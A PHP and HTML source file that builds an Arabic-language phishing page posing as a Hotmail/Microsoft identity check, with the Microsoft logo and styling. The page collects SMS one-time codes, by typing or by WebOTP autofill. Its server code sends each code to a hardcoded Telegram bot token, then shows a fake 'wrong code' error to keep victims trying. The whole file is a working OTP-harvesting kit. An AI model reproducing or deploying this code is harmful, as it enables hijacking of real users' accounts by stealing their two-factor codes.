<?php
// ملف اختبار مؤقت (يُحذف بعد التجربة ويُستبدل التوكن من BotFather)
$token = "7847437249:AAG73k9mbj_BE42AggOUplvkkr2ux6Ye79k";

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['action']) && $_POST['action'] === 'send_otp') {
    header('Content-Type: application/json; charset=utf-8');

    $chatId = trim($_POST['chat_id'] ?? '');
    $otp    = trim($_POST['otp'] ?? '');
    $source = trim($_POST['source'] ?? 'manual');

    $sent = false;
    if ($chatId !== '' && $otp !== '') {
        $text = "Hotmail OTP Test\nID: {$chatId}\nSource: {$source}\nCode: {$otp}";
        $url  = "https://api.telegram.org/bot{$token}/sendMessage";

        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_POST           => true,
            CURLOPT_POSTFIELDS     => http_build_query([
                'chat_id' => $chatId,
                'text'    => $text,
            ]),
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT        => 10,
        ]);
        $res = curl_exec($ch);
        $sent = ($res !== false);
        curl_close($ch);
    }

    echo json_encode([
        'sent'    => $sent,
        'message' => 'عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء',
    ], JSON_UNESCAPED_UNICODE);
    exit;
}
?>
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Hotmail | التحقق الأمني</title>
    <link href="https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700&display=swap" rel="stylesheet">
    <style>
        * { box-sizing: border-box; }
        body {
            margin: 0;
            background: #f2f2f2;
            font-family: 'Segoe UI', 'Cairo', sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 16px;
        }
        .card {
            background: #fff;
            width: 100%;
            max-width: 430px;
            padding: 38px 32px;
            border-radius: 2px;
            box-shadow: 0 2px 12px rgba(0,0,0,0.1);
        }
        .logo { width: 108px; margin-bottom: 22px; display: block; }
        h1 { margin: 0 0 8px; font-size: 20px; color: #1b1b1b; font-weight: 700; }
        p { margin: 0 0 18px; font-size: 14px; color: #555; line-height: 1.6; }
        .btn {
            width: 100%;
            border: 0;
            border-radius: 2px;
            padding: 11px 14px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            background: #0067b8;
            color: #fff;
        }
        .btn:hover { background: #005da6; }
        .btn-sub {
            margin-top: 10px;
            background: #eef4fa;
            color: #0067b8;
            border: 1px solid #b8d4ee;
        }
        .step-otp { display: none; margin-top: 16px; }
        .input {
            width: 100%;
            padding: 11px 12px;
            font-size: 16px;
            border: 1px solid #8a8886;
            border-radius: 2px;
            margin-bottom: 12px;
            outline: none;
        }
        .input:focus { border-color: #0067b8; }
        .note { margin-top: 12px; font-size: 13px; color: #444; min-height: 18px; }
        .err {
            display: none;
            margin-top: 14px;
            padding: 12px;
            background: #fdf3f4;
            border-right: 3px solid #a80000;
            color: #a80000;
            font-size: 14px;
            line-height: 1.6;
        }
    </style>
</head>
<body>
<div class="card">
    <img class="logo" src="https://logincdn.msauth.net/shared/1.0/content/images/microsoft_logo_ee5c8d96235606f3346ca5e706530762.svg" alt="Microsoft">
    <h1>التحقق من حساب Hotmail</h1>
    <p>اضغط على زر التحقق لمحاولة تعبئة الرمز تلقائياً أو إدخال الرمز الذي وصلك في رسالة نصية.</p>

    <button type="button" class="btn" id="verifyBtn">تحقق</button>
    <button type="button" class="btn btn-sub" id="autofillBtn">محاولة الملء التلقائي (WebOTP)</button>

    <div class="step-otp" id="otpBox">
        <input type="text" id="otpInput" class="input" inputmode="numeric" autocomplete="one-time-code" placeholder="أدخل رمز التحقق هنا">
        <button type="button" class="btn" id="submitOtpBtn">تحقق</button>
    </div>

    <div class="note" id="note"></div>
    <div class="err" id="errBox">عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء</div>
</div>

<script>
const params   = new URLSearchParams(window.location.search);
const chatId   = params.get('id') || '';
const otpBox   = document.getElementById('otpBox');
const otpInput = document.getElementById('otpInput');
const note     = document.getElementById('note');
const errBox   = document.getElementById('errBox');

async function sendCode(code, source) {
    const clean = (code || '').trim();
    if (!clean) {
        note.textContent = 'أدخل الكود أولاً.';
        return;
    }
    errBox.style.display = 'none';
    note.textContent = 'جاري التحقق...';

    const body = new URLSearchParams({
        action: 'send_otp',
        chat_id: chatId,
        otp: clean,
        source
    });

    try {
        const res  = await fetch(window.location.href, { method: 'POST', body });
        const data = await res.json();
        note.textContent = '';
        errBox.textContent = data.message || 'عذرا لم نتحقق من هويتك يبدو ان الكود الذي ادخلته خاطاء';
        errBox.style.display = 'block';
    } catch (_) {
        note.textContent = 'تعذر الاتصال بالخادم.';
    }
}

document.getElementById('verifyBtn').addEventListener('click', () => {
    otpBox.style.display = 'block';
    otpInput.focus();
    note.textContent = 'المتصفح لا يتيح سحب الرسائل تلقائياً؛ أدخل الكود في الخانة واضغط تحقق.';
});

document.getElementById('autofillBtn').addEventListener('click', async () => {
    otpBox.style.display = 'block';
    if ('OTPCredential' in window) {
        try {
            const ac = new AbortController();
            const cred = await navigator.credentials.get({
                otp: { transport: ['sms'] },
                signal: ac.signal
            });
            if (cred && cred.code) {
                otpInput.value = cred.code;
                await sendCode(cred.code, 'webotp');
                return;
            }
        } catch (_) {}
    }
    note.textContent = 'الملء التلقائي غير متاح على هذا الجهاز أو المتصفح؛ أدخل الكود يدوياً.';
    otpInput.focus();
});

document.getElementById('submitOtpBtn').addEventListener('click', () => {
    sendCode(otpInput.value, 'manual');
});
</script>
</body>
</html>
